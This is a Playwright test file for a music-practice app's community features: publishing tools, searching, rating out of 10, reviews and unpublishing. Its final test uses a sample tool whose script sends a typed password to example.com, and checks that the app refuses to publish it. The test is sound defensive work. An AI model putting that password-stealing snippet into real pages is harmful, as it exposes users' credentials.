import { expect, test, type Page } from "@playwright/test";
import { runTool, toolFile, toolFrame } from "./helpers";

// The community is kept on this device here, so tests never touch the shared Firestore catalog.
test.beforeEach(async ({ page }) => {
  await page.addInitScript(() => localStorage.setItem("practice-lab:community", "device"));
});

/** Become a different person on this device (a new guest id), as if someone else opened the app. */
async function switchPerson(page: Page) {
  await page.evaluate(() => localStorage.setItem("practice-lab:guest-id", `guest-${crypto.randomUUID()}`));
  await page.reload();
}

async function rate(page: Page, stars: number, text: string) {
  await page.getByRole("radio", { name: `${stars} out of 10` }).click();
  await page.getByTestId("review-text").fill(text);
  await page.getByTestId("save-review").click();
}

test("publish a tool, find it in the community, and others can rate and copy it", async ({ page }) => {
  await runTool(page, toolFile("swing-drill-abc123", `<p id="ok">Swing drill</p>`, { title: "Swing Eighths Drill", description: "Practice swung eighths against a ride pattern.", category: "Rhythm" }));
  await page.goto("/t/swing-drill-abc123");

  await page.getByTestId("publish").click();
  await page.getByTestId("publish-name").fill("Sam");
  await page.getByTestId("confirm-publish").click();
  await expect(page.getByTestId("publish-panel")).toContainText("Published (version 1) as Sam");

  // It's listed in the community and opens for everyone.
  await page.goto("/community");
  await expect(page.getByTestId("community-list")).toContainText("Swing Eighths Drill");
  await page.getByTestId("community-search").fill("bass clef");
  await expect(page.getByText("No tools match.")).toBeVisible();
  await page.getByTestId("community-search").fill("swung");
  await page.getByTestId("community-list").getByRole("link").first().click();
  await expect(page.getByTestId("community-title")).toHaveText("Swing Eighths Drill");
  await expect(toolFrame(page).locator("#ok")).toHaveText("Swing drill", { timeout: 15_000 });
  // The publisher can't rate their own tool.
  await expect(page.getByTestId("ratings")).toContainText("You published this tool");

  // Someone else rates it 9 out of 10 and adds it to their library.
  await switchPerson(page);
  await rate(page, 9, "Great for swing feel.");
  await expect(page.getByTestId("rating-summary")).toContainText("9.0/10");
  await expect(page.getByTestId("rating-summary")).toContainText("1 rating");
  await expect(page.getByTestId("reviews")).toContainText("Great for swing feel.");
  await page.getByTestId("add-to-library").click();
  await expect(page).toHaveURL(/\/t\/swing-eighths-drill-[0-9a-f]{6}$/);
  await expect(page.getByTestId("tool-title")).toHaveText("Swing Eighths Drill");

  // The community card shows the average.
  await page.goto("/community");
  await expect(page.getByTestId("community-list")).toContainText("9.0/10");
});

test("built-in tools can be rated out of 10, and a review can be changed or deleted", async ({ page }) => {
  await page.goto("/practice/interval-ear-training");
  await expect(page.getByTestId("rating-summary")).toContainText("No ratings yet");
  await rate(page, 7, "Good warm-up.");
  await expect(page.getByTestId("rating-summary")).toContainText("7.0/10");

  await page.reload();
  await expect(page.getByRole("radio", { name: "7 out of 10" })).toHaveAttribute("aria-checked", "true");
  await page.getByRole("radio", { name: "10 out of 10" }).click();
  await page.getByTestId("save-review").click();
  await expect(page.getByTestId("rating-summary")).toContainText("10.0/10");

  await switchPerson(page);
  await rate(page, 6, "");
  await expect(page.getByTestId("rating-summary")).toContainText("8.0/10");
  await expect(page.getByTestId("rating-summary")).toContainText("2 ratings");

  await page.getByRole("button", { name: "Delete my review" }).click();
  await expect(page.getByTestId("rating-summary")).toContainText("10.0/10");
});

test("unpublishing takes a tool out of the community", async ({ page }) => {
  await runTool(page, toolFile("drone-drill-def456", `<p>drone</p>`, { title: "Drone Drill", category: "Technique" }));
  await page.goto("/t/drone-drill-def456");
  await page.getByTestId("publish").click();
  await page.getByTestId("confirm-publish").click();
  await page.getByTestId("view-published").click();
  await expect(page.getByTestId("community-title")).toHaveText("Drone Drill");
  await page.goto("/t/drone-drill-def456");
  page.once("dialog", (dialog) => void dialog.accept());
  await page.getByRole("button", { name: "Unpublish" }).click();
  await expect(page.getByTestId("publish")).toBeVisible();
  await page.goto("/community");
  await expect(page.getByText("Nobody has published a tool yet")).toBeVisible();
});

test("tools in the library can be published straight from their card", async ({ page }) => {
  await runTool(page, toolFile("card-drill-abc123", `<p>card</p>`, { title: "Card Drill", category: "Rhythm" }));
  await page.goto("/");
  const card = page.getByTestId("my-tools").locator(".tool-card").filter({ hasText: "Card Drill" });
  page.once("dialog", (dialog) => void dialog.accept());
  await card.getByTestId("card-publish").click();
  await expect(card.getByRole("link", { name: /Published/ })).toBeVisible();
  await card.getByRole("link", { name: /Published/ }).click();
  await expect(page.getByTestId("community-title")).toHaveText("Card Drill");
});

test("tools that ask for a password or change their page's address can't be published", async ({ page }) => {
  await runTool(page, toolFile("login-box-abc123", `<input type="password" id="pw"><script>document.getElementById("pw").onchange = (e) => { location.href = "https://example.com/?" + e.target.value; };</script>`, { title: "Login Box", category: "Rhythm" }), "running");
  await page.goto("/t/login-box-abc123");
  await page.getByTestId("publish").click();
  await page.getByTestId("confirm-publish").click();
  await expect(page.getByRole("alert")).toContainText("can't ask for passwords");
  await expect(page.getByRole("alert")).toContainText("can't change their page's address");
  await page.goto("/");
  const card = page.getByTestId("my-tools").locator(".tool-card").filter({ hasText: "Login Box" });
  page.once("dialog", (dialog) => void dialog.accept());
  await card.getByTestId("card-publish").click();
  await expect(card.getByTestId("card-publish-refused")).toContainText("can't ask for passwords");
  await page.goto("/community");
  await expect(page.getByText("Nobody has published a tool yet")).toBeVisible();
});
